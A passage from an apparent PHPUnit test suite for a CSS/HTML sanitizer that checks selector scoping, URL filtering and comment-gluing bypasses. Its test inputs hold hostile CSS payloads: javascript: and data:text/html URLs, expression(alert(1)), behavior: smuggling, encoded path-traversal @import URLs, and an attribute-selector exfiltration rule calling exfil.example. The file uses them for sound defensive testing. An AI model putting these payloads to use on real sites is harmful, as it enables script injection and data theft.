            'forgiving :is(&, @@@, footer)' => ['', '.ohc-a { :is(&, @@@, footer) { color: red; } }'],
            'forgiving :is(.ohc-a, , footer)' => [':is(.ohc-a, , footer) { color: red; }'],
            'empty comma branch' => ['.ohc-a, , .ohc-b { color: red; }'],
            'depth-2 :is(&, footer)' => ['', '.ohc-a { .ohc-b { :is(&, footer) { color: red; } } }'],
            'depth-2 descendant ~ footer' => ['', '.ohc-a { p { ~ footer { color: red; } } }'],
            'depth-2 child & ~ span' => ['', '.ohc-a { > p { & ~ span { color: red; } } }'],
            'nested :is(& ~ p, .ohc-b)' => ['', '.ohc-a { :is(& ~ p, .ohc-b) { color: red; } }'],
            'nested :not(:is(&))' => ['', '.ohc-a { :not(:is(&)) { color: red; } }'],
            'nested :has(&, footer)' => ['', '.ohc-a { :has(&, footer) { color: red; } }'],
            'nested ~ :is(&, footer)' => ['', '.ohc-a { ~ :is(&, footer) { color: red; } }'],
            'nested comment-glued type' => ['', '.ohc-a/*c*/footer { color: red; }'],
            'escaped :is(&, *)' => ['', '.ohc-a { :\\69 s(&, *) { color: red; } }'],
        ];
    }

    public function testC7High1AllowsValidNestedSelectors(): void
    {
        $leftover = '.ohc-a {'
            . ' &:hover { color: red; }'
            . ' > p { margin: 0; }'
            . ' :is(&, .ohc-b) { padding: 4px; }'
            . ' &:is(:hover, :focus) { opacity: 0.9; }'
            . ' @media (min-width: 1px) { & > span { font-weight: 700; } }'
            . ' @layer inner { & .ohc-b { gap: 4px; } }'
            . ' .ohc-b { & > span { line-height: 1.4; } }'
            . ' + .ohc-b { border: 1px solid #000; }'
            . ' body & { display: block; }'
            . '}';

        $res = $this->sanitizer->sanitize(
            new DialectPayload('<div class="ohc-a"><p><span>ok</span></p></div>', '', $leftover),
            ['requiredPrefix' => 'ohc-']
        );

        $this->assertStringContainsString(':is(&, .ohc-b)', $res->leftoverCss);
        $this->assertStringContainsString('&:hover', $res->leftoverCss);
    }

    /**
     * Property-based style test for C7 HIGH-1:
     * Generates hundreds of selector variants across nesting depths 1–3, `&` positions,
     * `:is/:where/:not/:has`, combinators, escapes, comments, and whitespace, then checks
     * EVERY accepted selector with an independent slow DNF reference checker.
     */
    public function testC7High1PropertyBasedSelectorScopingAgainstIndependentReferenceChecker(): void
    {
        $prefix = 'ohc-';
        $acceptedCount = 0;
        $rejectedCount = 0;
        $checkedCount = 0;

        $atomsSafe = ['.ohc-a', '.ohc-b', '.\\6f hc-c', 'div.ohc-a', '.ohc-a[data-x="1"]'];
        $atomsUnsafe = ['*', 'footer', 'body', 'html', ':root', '#main', '[data-x]', '.unprefixed'];
        $combinators = [' ', ' > ', ' + ', ' ~ '];
        $wsVariants = ['', ' ', "\n\t", '/*c*/'];

        /** @var list<string> $cases */
        $cases = [];

        // Depth 1: combinators, :is/:where/:not/:has, escapes, comments.
        foreach ($atomsSafe as $a) {
            foreach ($atomsUnsafe as $u) {
                foreach ($combinators as $comb) {
                    $cases[] = "{$a}{$comb}{$u} { color: red; }";
                    $cases[] = "{$u}{$comb}{$a} { color: red; }";
                }
                $cases[] = ":is({$a}, {$u}) { color: red; }";
                $cases[] = ":where({$u}, {$a}) { color: red; }";
                $cases[] = ":not({$a}) { color: red; }";
                $cases[] = "{$u}:has({$a}) { color: red; }";
                $cases[] = "{$a}:is({$a}, {$u}) { color: red; }";
                $cases[] = "{$a} :is({$u}, span) { color: red; }";
                $cases[] = "{$a} ~ :where({$a}, {$u}) { color: red; }";
            }
        }

        // Depth 2: nesting with &, implicit descendant, relative combinators, :is/:where/:not/:has, comments, whitespace.
        $nestedTemplates = [
            ':is(&, %s)',
            ':where(%s, &)',
            ':is(:is(&), %s)',
            ':not(&)',
            '%s:not(&)',
            '%s:has(&)',
            ':has(&, %s)',
            '& ~ %s',
            '& + %s',
            '& > %s',
            '& %s',
            '~ %s',
            '+ %s',
            '> %s',
            '%s',
            '%s &',
            '&:is(:hover, %s)',
            ':is(&) ~ %s',
            ':is(&, %s) > span',
            ':nth-child(2 of &, %s)',
            ':\\69 s(&/*c*/, %s)',
            '/*lead*/ :where( & , %s ) /*trail*/',
        ];

        foreach ($nestedTemplates as $tpl) {
            foreach (array_merge(['*', 'footer', 'body', ':root', '#nav', '[data-y]', '.ohc-b', '.evil']) as $branch) {
                $inner = sprintf($tpl, $branch);
                $cases[] = ".ohc-a { {$inner} { color: red; } }";
            }
        }

        // Depth 2 inside nested at-rules.
        foreach (['@media (min-width: 1px)', '@supports (display: block)', '@layer sub', '@starting-style', '@scope (.ohc-b)'] as $at) {
            foreach ([':is(&, *)', ':where(&, footer)', '~ footer', '& > p', '.ohc-b', 'footer', '& ~ .ohc-b'] as $sel) {
                $cases[] = ".ohc-a { {$at} { {$sel} { color: red; } } }";
            }
        }

        // Depth 3: multi-level nesting combinations with varied whitespace/comments.
        $lvl2Choices = ['&', '.ohc-b', '> p', 'span', ':is(&, .ohc-b)', '& > .ohc-b'];
        $lvl3Choices = [
            ':is(&, *)',
            ':where(&, footer)',
            '~ footer',
            '& ~ p',
            '& + .ohc-c',
            '> em',
            ':not(&)',
            'body:has(&)',
            ':is(&, .ohc-c)',
            'span',
            ':is(body)',
        ];
        foreach ($lvl2Choices as $idx2 => $l2) {
            foreach ($lvl3Choices as $idx3 => $l3) {
                $ws = $wsVariants[($idx2 + $idx3) % count($wsVariants)];
                $cases[] = ".ohc-a { {$ws}{$l2} { {$l3} { color: red; } } }";
            }
        }

        $this->assertGreaterThanOrEqual(350, count($cases), 'Property test must cover several hundred selector variants.');

        foreach ($cases as $css) {
            $checkedCount++;
            $accepted = true;
            $res = null;
            try {
                $res = $this->sanitizer->sanitize(
                    new DialectPayload('<div class="ohc-a"><span class="ohc-b">x</span></div>', '', $css),
                    ['requiredPrefix' => $prefix]
                );
            } catch (InvalidArgumentException) {
                $accepted = false;
            }

            if ($accepted && $res !== null) {
                $acceptedCount++;
                $emitted = trim($res->css . "\n" . $res->leftoverCss);
                $this->assertFalse(
                    CssTokenizer::containsCommentDelimiterOutsideStrings($emitted),
                    'Emitted CSS contained comment delimiter outside strings: ' . $emitted
                );
                $this->assertTrue(
                    self::independentReferenceCssIsScoped($css, $prefix),
                    'Independent reference checker rejected input selector accepted by DialectSanitizer: ' . $css
                );
                $this->assertTrue(
                    self::independentReferenceCssIsScoped($emitted, $prefix),
                    'Independent reference checker rejected EMITTED selector from DialectSanitizer: ' . $emitted
                );
                // Round-trip stability check on emitted output.
                $res2 = $this->sanitizer->sanitize(
                    new DialectPayload('<div class="ohc-a"><span class="ohc-b">x</span></div>', $res->css, $res->leftoverCss),
                    ['requiredPrefix' => $prefix]
                );
                $this->assertSame($res->css, $res2->css, 'Emitted dialect CSS must be stable across re-sanitisation.');
                $this->assertSame($res->leftoverCss, $res2->leftoverCss, 'Emitted leftover CSS must be stable across re-sanitisation.');
            } else {
                $rejectedCount++;
            }
        }

        $this->assertGreaterThan(50, $acceptedCount, 'Generator should exercise valid scoped selectors.');
        $this->assertGreaterThan(200, $rejectedCount, 'Generator should exercise invalid unscoped selectors.');
        $this->assertSame($checkedCount, $acceptedCount + $rejectedCount);
    }

    /**
     * Regression for C7 MEDIUM-1:
     * Custom properties holding URLs, `@property` `initial-value` URLs, and `var()`/bare strings
     * inside `image-set()`, `-webkit-image-set()`, `image()`, `cross-fade()`, and `element()`.
     */
    public function testC7Medium1ValidatesCustomPropertyUrlsImageFunctionsAndAtPropertyInitialValues(): void
    {
        // 1. Exact C7 repro: http: inside custom property used by image-set(var(--u)) in dialect & leftover.
        foreach (
            [
                ['.ohc-c { --u: "http://evil.test/http.png"; background-image: image-set(var(--u) 1x); }', ''],
                ['', '.ohc-c { --u: "http://evil.test/http.png"; background-image: image-set(var(--u) 1x); }'],
                ['.ohc-a { background-image: image-set(var(--u) 1x); } .ohc-b { --u: "http://evil.test/http.png"; }', ''],
                ['.ohc-a { background-image: image-set(var(--u) 1x); }', '.ohc-b { --u: "http://evil.test/http.png"; }'],
                ['.ohc-a { --a: var(--b); --b: "javascript:alert(1)"; background-image: image-set(var(--a) 1x); }', ''],
                ['.ohc-a { --bad: "data:text/html,<script>1</script>"; background-image: -webkit-image-set(var(--bad) 1x); }', ''],
                ['.ohc-a { --bad: "http://evil.test/i.png"; background-image: image(var(--bad)); }', ''],
                ['.ohc-a { --bad: "http://evil.test/cf.png"; background-image: cross-fade(var(--bad), "https://cdn.example/ok.png"); }', ''],
                ['.ohc-a { --bad: "http://evil.test/el.png"; background-image: element(var(--bad)); }', ''],
                ['.ohc-a { background-image: cross-fade("https://cdn.example/a.png", "javascript:x"); }', ''],
                ['.ohc-a { background-image: element("http://evil.test/el.png"); }', ''],
                ['.ohc-a { background-image: image-set(var(--undefined-ok, "http://evil.test/fallback.png") 1x); }', ''],
            ] as [$css, $left]
        ) {
            $res = $this->sanitizer->sanitize(
                new DialectPayload('<div class="ohc-a ohc-b ohc-c"></div>', $css, $left),
                ['requiredPrefix' => 'ohc-']
            );
            $combined = $res->css . "\n" . $res->leftoverCss;
            $this->assertStringNotContainsString('http://evil.test', $combined, 'http: URL leaked: ' . $combined);
            $this->assertStringNotContainsString('javascript:', strtolower($combined));
            $this->assertStringNotContainsString('data:text/html', strtolower($combined));
            $this->assertStringNotContainsString('image-set(', $combined, 'image-set referencing failed var must be stripped: ' . $combined);
            $this->assertStringNotContainsString('cross-fade(', $combined);
            $this->assertStringNotContainsString('element(', $combined);
            $this->assertNotNull($this->findByType($res->findings, 'stripped_unsafe_css'));
        }

        // 2. Registered @property initial-value with http: rejected, and image-set(var(--ohc-u)) stripped.
        $badAtProp = $this->sanitizer->sanitize(
            new DialectPayload(
                '<div class="ohc-a"></div>',
                '.ohc-a { background-image: image-set(var(--ohc-u) 1x); }',
                '@property --ohc-u { syntax: "*"; inherits: false; initial-value: "http://evil.test/prop.png"; }'
            ),
            ['requiredPrefix' => 'ohc-']
        );
        $this->assertStringNotContainsString('http://evil.test', $badAtProp->leftoverCss);
        $this->assertStringNotContainsString('image-set(', $badAtProp->css);
        $this->assertNotNull($this->findByType($badAtProp->findings, 'stripped_unsafe_css'));

        // 3. Safe // and https:// custom properties + @property initial-values + undefined external var() allowed.
        $good = $this->sanitizer->sanitize(
            new DialectPayload(
                '<div class="ohc-a"></div>',
                '.ohc-a { --u: "//cdn.example/a.png"; --font: "Inter", sans-serif; --label: "alpha; beta"; background-image: image-set(var(--u) 1x, var(--theme-external) 2x); }',
                '@property --ohc-bg { syntax: "*"; inherits: false; initial-value: "//cdn.example/prop.png"; }'
            ),
            ['requiredPrefix' => 'ohc-']
        );
        $this->assertStringContainsString('--u: "https://cdn.example/a.png";', $good->css);
        $this->assertStringContainsString('--font: "Inter", sans-serif;', $good->css);
        $this->assertStringContainsString('image-set(var(--u) 1x, var(--theme-external) 2x)', $good->css);
        $this->assertStringContainsString('initial-value: "https://cdn.example/prop.png";', $good->leftoverCss);
        $this->assertNull($this->findByType($good->findings, 'stripped_unsafe_css'));

        // 4. Attribute-selector exfiltration via custom property URL triggers finding.
        $attrExfil = $this->sanitizer->sanitize(
            new DialectPayload(
                '<div class="ohc-a"></div>',
                '',
                '.ohc-a[data-tok="x"] { --u: "//exfil.example/a.png"; background-image: image-set(var(--u) 1x); }'
            ),
            ['requiredPrefix' => 'ohc-']
        );
        $this->assertNotNull($this->findByType($attrExfil->findings, 'css_attr_selector_external_url'));
    }

    /**
     * Regression for C7 LOW-1 & mutant M14:
     * Reject percent-encoded dot segments, double-encoded dot segments, encoded slashes,
     * backslashes, and non-/inter/ paths on rsms.me in @import URLs.
     */
    public function testC7Low1ImportAllowlistRejectsEncodedDotSegmentsBackslashesAndWrongPaths(): void
    {
        $leftover = implode("\n", [
            '@import url(https://rsms.me/inter/inter.css);',
            '@import url(https://rsms.me/other.css);',
            '@import url(https://rsms.me/interx.css);',
            '@import url(https://rsms.me/inter/%2e%2e/evil.css);',
            '@import url(https://rsms.me/inter/%2E%2E/evil.css);',
            '@import url(https://rsms.me/inter/%252e%252e/evil.css);',
            '@import url(https://rsms.me/inter/%2f..%2fevil.css);',
            '@import url(https://rsms.me/inter/a%5c..%5cevil.css);',
            '@import url("https://rsms.me/inter/a\\\\..\\\\evil.css");',
        ]);

        $res = $this->sanitizer->sanitize(
            new DialectPayload('<div class="ohc-a"></div>', '', $leftover),
            ['requiredPrefix' => 'ohc-']
        );

        $this->assertStringContainsString('https://rsms.me/inter/inter.css', $res->leftoverCss);
        $this->assertStringNotContainsString('other.css', $res->leftoverCss);
        $this->assertStringNotContainsString('interx.css', $res->leftoverCss);
        $this->assertStringNotContainsString('evil.css', $res->leftoverCss);

        $disallowed = $this->findByType($res->findings, 'stripped_disallowed_import');
        $this->assertNotNull($disallowed);
        $this->assertSame(8, $disallowed->count);
    }

    /**
     * Regression for C7 LOW-5:
     * Protocol-relative // normalisation must NOT HTML-entity-decode CSS tokens or double-decode SVG style attributes.
     */
    public function testC7Low5ProtocolRelativeNormalisationDoesNotDecodeHtmlEntitiesInCss(): void
    {
        $html = '<div class="ohc-a"></div><svg class="ohc-a"><rect style="fill:url(//h.test/&amp;lt;/style&amp;gt;#a)"/></svg>';
        $css = '.ohc-a { background: url(//h.test/a&#41;;color:red); }'
            . ' .ohc-b { background: url("//h.test/&lt;/style&gt;"); }';
        $leftover = '@import "//fonts.googleapis.com/css?x=&lt;/style&gt;";';

        $res = $this->sanitizer->sanitize(
            new DialectPayload($html, $css, $leftover),
            ['requiredPrefix' => 'ohc-']
        );

        $this->assertStringContainsString('url(https://h.test/a&#41;;color:red)', $res->css);
        $this->assertStringNotContainsString('a);color:red', $res->css);
        $this->assertStringContainsString('url("https://h.test/&lt;/style&gt;")', $res->css);
        $this->assertStringContainsString('@import "https://fonts.googleapis.com/css?x=&lt;/style&gt;";', $res->leftoverCss);
        $this->assertStringContainsString('url(https://h.test/&amp;lt;/style&amp;gt;#a)', $res->html);
    }

    /**
     * Regression for C7 mutant M12:
     * Protocol-relative `//` iframe src is rewritten to explicit `https://` when `allowIframes` is true,
     * and removed when `allowIframes` is false.
     */
    public function testC7M12IframeProtocolRelativeUrlRewrittenToHttpsWhenAllowed(): void
    {
        $html = '<div class="ohc-wrap"><iframe src="//player.vimeo.com/video/456"></iframe></div>';

        $blocked = $this->sanitizer->sanitize(new DialectPayload($html));
        $this->assertStringNotContainsString('<iframe', strtolower($blocked->html));

        $allowed = $this->sanitizer->sanitize(new DialectPayload($html), ['allowIframes' => true]);
        $this->assertStringContainsString('<iframe src="https://player.vimeo.com/video/456">', $allowed->html);
        $this->assertStringNotContainsString('"//player.vimeo.com', $allowed->html);
    }

    /**
     * Regression for C9 HIGH-1:
     * Comment-gluing selector scoping bypasses inside `[...]`, `:lang()`, `:nth-child()`,
     * nested selectors, dialect CSS, unquoted `url()` comment-skip smuggling, and
     * comment-split `#id` / `::before` tokens MUST be rejected.
     */
    #[DataProvider('c9High1CommentGluingBypassProvider')]
    public function testC9High1RejectsCommentGluingSelectorScopingBypasses(string $css, string $leftoverCss = ''): void
    {
        $this->expectException(InvalidArgumentException::class);
        $this->sanitizer->sanitize(
            new DialectPayload('<div class="ohc-a"><span class="ohc-b">x</span></div>', $css, $leftoverCss),
            ['requiredPrefix' => 'ohc-']
        );
    }

    /**
     * @return array<string, array{0: string, 1?: string}>
     */
    public static function c9High1CommentGluingBypassProvider(): array
    {
        return [
            'c9 report leftover [class//**/*] .ohc-a [x*/**//]' => [
                '',
                '[class//**/*] .ohc-a [x*/**//] { display: none !important; }',
            ],
            'c9 report dialect [class//**/*] .ohc-a [x*/**//]' => [
                '[class//**/*] .ohc-a [x*/**//] { color: red; }',
            ],
            'c9 report *[x//**/*].ohc-a[y*/**//]' => [
                '',
                '*[x//**/*].ohc-a[y*/**//] { display: none !important; }',
            ],
            'c9 report nested [x//**/*] & [y*/**//]' => [
                '',
                '.ohc-a { [x//**/*] & [y*/**//] { color: red; } }',
            ],
            'c9 report :lang(en //**/*) .ohc-a :lang(*/**//)' => [
                '',
                'div:lang(en //**/*) .ohc-a :lang(*/**//) { display: none !important; }',
            ],
            'c9 report :nth-child(2 //**/*) .ohc-a :nth-child(1 */**//)' => [
                '',
                'div:nth-child(2 //**/*) .ohc-a :nth-child(1 */**//) { display: none !important; }',
            ],
            'url(/*); } body { ... } comment-skip escape' => [
                '',
                '.ohc-a { background: url(/*); } body { display: none !important; } .ohc-x { a: (*/https://example.com/a.png); }',
            ],
            'comment-split attr operator [data-x~/*c*/="1"]' => [
                '',
                '.ohc-a[data-x~/*c*/="1"] { color: red; }',
            ],
            'comment-split hash #/*c*/ohc-id' => [
                '',
                '.ohc-a #/*c*/ohc-id { color: red; }',
            ],
            'comment-split double colon :/*c*/:before' => [
                '',
                '.ohc-a:/*c*/:before { content: "x"; }',
            ],
            'comment-split namespace [xml/*c*/|lang="en"]' => [
                '',
                '.ohc-a[xml/*c*/|lang="en"] { color: red; }',
            ],
        ];
    }

    /**
     * Regression for C9 HIGH-1(b):
     * Attribute selectors `[...]` must satisfy real CSS Selectors Level 4 grammar.
     */
    public function testC9High1ValidatesAttributeSelectorGrammar(): void
    {
        $validLeftover = implode("\n", [
            '.ohc-a[disabled] { opacity: 0.5; }',
            '.ohc-a[data-x="1"] { color: red; }',
            ".ohc-a[data-x='foo'] { color: blue; }",
            '.ohc-a[data-x=foo] { color: green; }',
            '.ohc-a[data-x~="ohc-a"] { color: black; }',
            '.ohc-a[lang|="en"] { color: navy; }',
            '.ohc-a[data-x^="https" i] { color: teal; }',
            '.ohc-a[data-x$="pdf" S] { color: maroon; }',
            '.ohc-a[data-x*="bar"i] { color: olive; }',
            '.ohc-a[xml|lang="en" i] { color: purple; }',
            '.ohc-a[xml|lang|="en"] { color: gray; }',
            '.ohc-a[*|href] { color: brown; }',
            '.ohc-a[|href] { color: silver; }',
            '.ohc-a[data-x="a/*not-comment*/b"] { color: lime; }',
            '.ohc-a:nth-child(2n+1 of .ohc-b) { color: gold; }',
            '.ohc-a:lang(en, "fr-CA", *-CH) { color: coral; }',
        ]);

        $res = $this->sanitizer->sanitize(
            new DialectPayload('<div class="ohc-a"><span class="ohc-b">x</span></div>', '', $validLeftover),
            ['requiredPrefix' => 'ohc-']
        );
        $this->assertStringContainsString('[disabled]', $res->leftoverCss);
        $this->assertStringContainsString('[xml|lang="en" i]', $res->leftoverCss);
        $this->assertStringContainsString('[data-x="a/*not-comment*/b"]', $res->leftoverCss);
        $this->assertFalse(CssTokenizer::containsCommentDelimiterOutsideStrings($res->leftoverCss));

        foreach (
            [
                '.ohc-a[] { color: red; }',
                '.ohc-a[a b] { color: red; }',
                '.ohc-a[a==b] { color: red; }',
                '.ohc-a[a="b" x] { color: red; }',
                '.ohc-a[a="b" i s] { color: red; }',
                '.ohc-a[a="b" "c"] { color: red; }',
                '.ohc-a[a=123] { color: red; }',
                '.ohc-a[a=] { color: red; }',
                '.ohc-a[[a]] { color: red; }',
                '.ohc-a[a/b] { color: red; }',
                '.ohc-a[123] { color: red; }',
            ] as $badSelectorCss
        ) {
            try {
                $this->sanitizer->sanitize(
                    new DialectPayload('<div class="ohc-a"></div>', '', $badSelectorCss),
                    ['requiredPrefix' => 'ohc-']
                );
                $this->fail('Expected invalid attribute selector to be rejected: ' . $badSelectorCss);
            } catch (InvalidArgumentException) {
                $this->addToAssertionCount(1);
            }
        }
    }

    /**
     * Regression for C9 HIGH-1(a)/(c):
     * Comment removal must NEVER fuse adjacent tokens into `/*`, `*\/`, `url(`, `var(`,
     * `image-set(`, `expression(`, or `behavior:` in declaration values, custom properties,
     * at-rule preludes, or SVG inline styles; escaped at-rule names and unterminated strings
     * must be stripped; emitted CSS must never contain `/*` or `*\/` outside quoted strings.
     */
    public function testC9High1PreventsTokenFusionAndCommentDelimitersInValuesPreludesAndUrls(): void
    {
        // 1. Declaration value `//**/*` + subsequent rule containing `*/ } body { ... }` inside a string.
        $declPayload = ".ohc-a { color: red //**/*; }\n"
            . '.ohc-b { content: "*/ } body { display: none !important; } .ohc-c { a: \""; }';
        $resDecl = $this->sanitizer->sanitize(
            new DialectPayload('<div class="ohc-a ohc-b"></div>', '', $declPayload),
            ['requiredPrefix' => 'ohc-']
        );
        $this->assertFalse(CssTokenizer::containsCommentDelimiterOutsideStrings($resDecl->leftoverCss));
        $this->assertStringContainsString('color: red / *;', $resDecl->leftoverCss);
        $this->assertStringNotContainsString('red /*', $resDecl->leftoverCss);

        // 2. Comment-glued URL / custom-property URL / expression / behavior smuggling attempts.
        $smuggleCss = implode("\n", [
            '.ohc-a { background-image: u/**/rl(http://evil.test/a.png); }',
            '.ohc-a { background-image: u/**/rl("javascript:alert(1)"); }',
            '.ohc-a { background-image: \\75/*c*/rl("http://evil.test/hex1.png"); }',
            '.ohc-a { background-image: \\75/*c*/ rl("http://evil.test/hex2.png"); }',
            '.ohc-a { --u: "http://evil.test/var.png"; background-image: image-set(v/**/ar(--u) 1x); }',
            '.ohc-a { --u2: "http://evil.test/var2.png"; background-image: image-set(var(/*c*/--u2) 1x); }',
            '.ohc-a { background-image: i/**/mage-set("http://evil.test/is.png" 1x); }',
            '.ohc-a { background-image: url(/*c*/"http://evil.test/u.png"); }',
            '.ohc-a { behav/**/ior: url(https://example.com/x.htc); }',
            '.ohc-a { width: ex/**/pression(alert(1)); }',
            '.ohc-a { --x: */; --y: a\\/*; --z: a\\*/; --w: //**/*https://example.com/a.png; }',
        ]);
        $resSmuggle = $this->sanitizer->sanitize(
            new DialectPayload('<div class="ohc-a"></div>', '', $smuggleCss),
            ['requiredPrefix' => 'ohc-']
        );
        $out = $resSmuggle->leftoverCss;
        $this->assertFalse(CssTokenizer::containsCommentDelimiterOutsideStrings($out), 'Emitted CSS had comment delimiter outside strings: ' . $out);
        $this->assertStringNotContainsString('url(', strtolower($out));
        $this->assertStringNotContainsString('var(--u)', strtolower($out));
        $this->assertStringNotContainsString('var(--u2)', strtolower($out));
        $this->assertStringNotContainsString('http://evil.test/var2.png', $out);
        $this->assertStringNotContainsString('image-set("http://evil.test/is.png"', strtolower($out));
        $this->assertStringContainsString('i mage-set(', $out);
        $this->assertStringContainsString('v ar(--u)', $out);
        $this->assertStringNotContainsString('expression(', strtolower($out));
        $this->assertStringNotContainsString('behavior:', strtolower($out));
        $this->assertStringNotContainsString('http://evil.test/var.png', $out);
        $this->assertStringNotContainsString('http://evil.test/u.png', $out);
        // Hex-escaped `\75` must not swallow the space and fuse with `rl(` on re-tokenisation.
        foreach (CssTokenizer::tokenizeAll($out) as $tok) {
            $this->assertNotSame(CssTokenizer::T_URL, $tok['type']);
            if ($tok['type'] === CssTokenizer::T_FUNCTION) {
                $this->assertNotContains(strtolower($tok['value']), ['url', 'var', 'expression']);
            }
        }

        // 3. Escaped at-rule name injection (`@a\3b body\7b display\3a none\21 important\7d ;` and `@a\2f \2a ;`).
        $atInject = "@a\\3b body\\7b display\\3a none\\21 important\\7d ;\n"
            . "@a\\2f \\2a  bar;\n"
            . "@media screen //**/* { .ohc-a { color: red; } }\n"
            . "@layer a //**/* ;\n"
            . '.ohc-a { color: green; }';
        $resAt = $this->sanitizer->sanitize(
            new DialectPayload('<div class="ohc-a"></div>', '', $atInject),
            ['requiredPrefix' => 'ohc-']
        );
        $this->assertFalse(CssTokenizer::containsCommentDelimiterOutsideStrings($resAt->leftoverCss));
        $this->assertStringNotContainsString('body{', $resAt->leftoverCss);
        $this->assertStringNotContainsString('display:none', $resAt->leftoverCss);
        $this->assertStringContainsString('.ohc-a { color: green; }', $resAt->leftoverCss);
        $this->assertNotNull($this->findByType($resAt->findings, 'stripped_unsafe_css'));

        // 4. Unterminated string at EOF must be stripped (never emitted unclosed).
        $resUnterm = $this->sanitizer->sanitize(
            new DialectPayload('<div class="ohc-a"></div>', '', '.ohc-a { content: "unterminated'),
            ['requiredPrefix' => 'ohc-']
        );
        $this->assertSame('', $resUnterm->leftoverCss);
        $this->assertNotNull($this->findByType($resUnterm->findings, 'stripped_unsafe_css'));

        // 5. SVG inline style must also never fuse comment delimiters or `u/**/rl(`.
        $resSvg = $this->sanitizer->sanitize(
            new DialectPayload(
                '<svg class="ohc-a"><rect style="fill: red //**/*; --u: u/**/rl(http://evil.test/s.png)"></rect></svg>',
                '',
                ''
            ),
            ['requiredPrefix' => 'ohc-']
        );
        $this->assertStringNotContainsString('/*', $resSvg->html);
        $this->assertStringNotContainsString('url(', strtolower($resSvg->html));

        // 6. Even with requiredPrefix=null, comment-gluing must still never emit `/*` or `*/` outside strings.
        $resNoPrefix = $this->sanitizer->sanitize(
            new DialectPayload('<div></div>', '', '[class//**/*] .x [y*/**//] { color: red //**/*; }'),
            ['requiredPrefix' => null]
        );
        $this->assertFalse(CssTokenizer::containsCommentDelimiterOutsideStrings($resNoPrefix->leftoverCss));
    }

    /**
     * Regression for C9 HIGH-1(c):
     * Verify the defence-in-depth round-trip helper rejects rules that contain comment delimiters
     * outside strings, fail re-scoping, or are unstable across re-sanitisation, while keeping
     * valid neighbouring rules intact.
     */
    public function testC9High1RoundTripDefenceRejectsUnstableOrCommentContainingRules(): void
    {
        $method = new \ReflectionMethod(DialectSanitizer::class, 'verifyCssRoundTrip');
        $prefixProp = new \ReflectionProperty(DialectSanitizer::class, 'runRequiredPrefix');
        $findingsProp = new \ReflectionProperty(DialectSanitizer::class, 'findings');

        $sanitizer = new DialectSanitizer();
        $prefixProp->setValue($sanitizer, 'ohc-');
        $findingsProp->setValue($sanitizer, []);

        $goodRule = '.ohc-ok { color: green; }';
        $badCommentRule = '[class/*] .ohc-a [x*/] { display: none !important; }';
        $badUnscopedRule = 'body { display: none !important; }';
        $unstableRule = '.ohc-u { color: red;   }';

        [$dialectOut, $leftoverOut] = $method->invoke(
            $sanitizer,
            $goodRule,
            $goodRule . "\n" . $badCommentRule . "\n" . $badUnscopedRule . "\n" . $unstableRule,
            [$goodRule],
            [$goodRule, $badCommentRule, $badUnscopedRule, $unstableRule]
        );

        $this->assertSame($goodRule, $dialectOut);
        $this->assertSame($goodRule, $leftoverOut);

        $findings = $findingsProp->getValue($sanitizer);
        $this->assertArrayHasKey('stripped_unsafe_css', $findings);
        $this->assertSame(3, $findings['stripped_unsafe_css']['count']);
    }

    /**
     * Independent slow reference checker for property-based testing of CSS selector scoping.
     * Parses nested rules from raw CSS without sharing any helper with DialectSanitizer,
     * expands CSS nesting (`&` and implicit descendant/combinator nesting) and distributes
     * `:is()`/`:where()` into a DNF list of plain complex selectors, and checks that EVERY
     * resulting branch is strictly scoped to `$prefix`.
     */
    private static function independentReferenceCssIsScoped(string $css, string $prefix): bool
    {
        // Strip CSS comments leaving a space when adjacent non-ws chars could glue into `/*` or `*/`.
        $noComments = (string) preg_replace_callback(
            '#/\*.*?\*/#s',
            static fn (): string => '',
            $css
        );
        if (CssTokenizer::containsCommentDelimiterOutsideStrings($noComments)) {
            return false;
        }
        $rules = self::refExtractLeafSelectors($noComments, null);
        if ($rules === null || $rules === []) {
            return false;
        }
        foreach ($rules as $flatSelector) {
            if (!self::refCheckFlatSelector($flatSelector, $prefix)) {
                return false;
            }
        }
        return true;
    }

    /**
     * Recursively parse CSS blocks and expand nesting into flat selector strings.
     *
     * @return list<string>|null
     */
    private static function refExtractLeafSelectors(string $blockCss, ?string $parentSel): ?array
    {
        $out = [];
        $len = strlen($blockCss);
        $i = 0;

        while ($i < $len) {
            while ($i < $len && ctype_space($blockCss[$i])) {
                $i++;
            }
            if ($i >= $len) {
                break;
            }
            // Read prelude up to `{` or `;`.
            $start = $i;
            $paren = 0;
            $bracket = 0;
            while ($i < $len) {
                $ch = $blockCss[$i];
                if ($ch === '"' || $ch === "'") {
                    $q = $ch;
                    $i++;
                    while ($i < $len && $blockCss[$i] !== $q) {
                        if ($blockCss[$i] === '\\') {
                            $i++;
                        }
                        $i++;
                    }
                    $i++;
                    continue;
                }
                if ($ch === '(') {
                    $paren++;
                } elseif ($ch === ')' && $paren > 0) {
                    $paren--;
                } elseif ($ch === '[') {
                    $bracket++;
                } elseif ($ch === ']' && $bracket > 0) {
                    $bracket--;
                } elseif ($paren === 0 && $bracket === 0 && ($ch === '{' || $ch === ';')) {
                    break;
                }
                $i++;
            }
            $prelude = trim(substr($blockCss, $start, $i - $start));
            if ($i >= $len || $blockCss[$i] === ';') {
                $i++;
                continue;
            }
            // Read balanced `{ ... }` body.
            $bodyStart = $i + 1;
            $brace = 1;
            $i++;
            while ($i < $len && $brace > 0) {
                $ch = $blockCss[$i];
                if ($ch === '{') {
                    $brace++;
                } elseif ($ch === '}') {
                    $brace--;
                }
                $i++;
            }
            $body = substr($blockCss, $bodyStart, $i - $bodyStart - 1);

            if (str_starts_with($prelude, '@')) {
                $atName = strtolower((string) preg_replace('/^@([a-z-]+).*$/is', '$1', $prelude));
                $nextParent = ($parentSel !== null && in_array($atName, ['media', 'supports', 'container', 'layer', 'starting-style'], true))
                    ? $parentSel
                    : null;
                $sub = self::refExtractLeafSelectors($body, $nextParent);
                if ($sub === null) {
                    return null;
                }
                array_push($out, ...$sub);
                continue;
            }

            $expandedList = [];
            foreach (self::refSplitTopComma($prelude) as $branch) {
                $branch = trim($branch);
                if ($branch === '') {
                    return null;
                }
                $hasAmp = self::refContainsAmpOutsideBrackets($branch);
                $startsComb = preg_match('/^[>+~]/', $branch) === 1;
                if ($parentSel === null) {
                    if ($hasAmp || $startsComb) {
                        return null;
                    }
                    $expanded = $branch;
                } elseif ($hasAmp) {
                    $pWrap = ':is(' . $parentSel . ')';
                    $expanded = self::refReplaceAmpOutsideBrackets($branch, $pWrap);
                    if ($startsComb) {
                        $expanded = $pWrap . ' ' . $expanded;
                    }
                } elseif ($startsComb) {
                    $expanded = ':is(' . $parentSel . ') ' . $branch;
                } else {
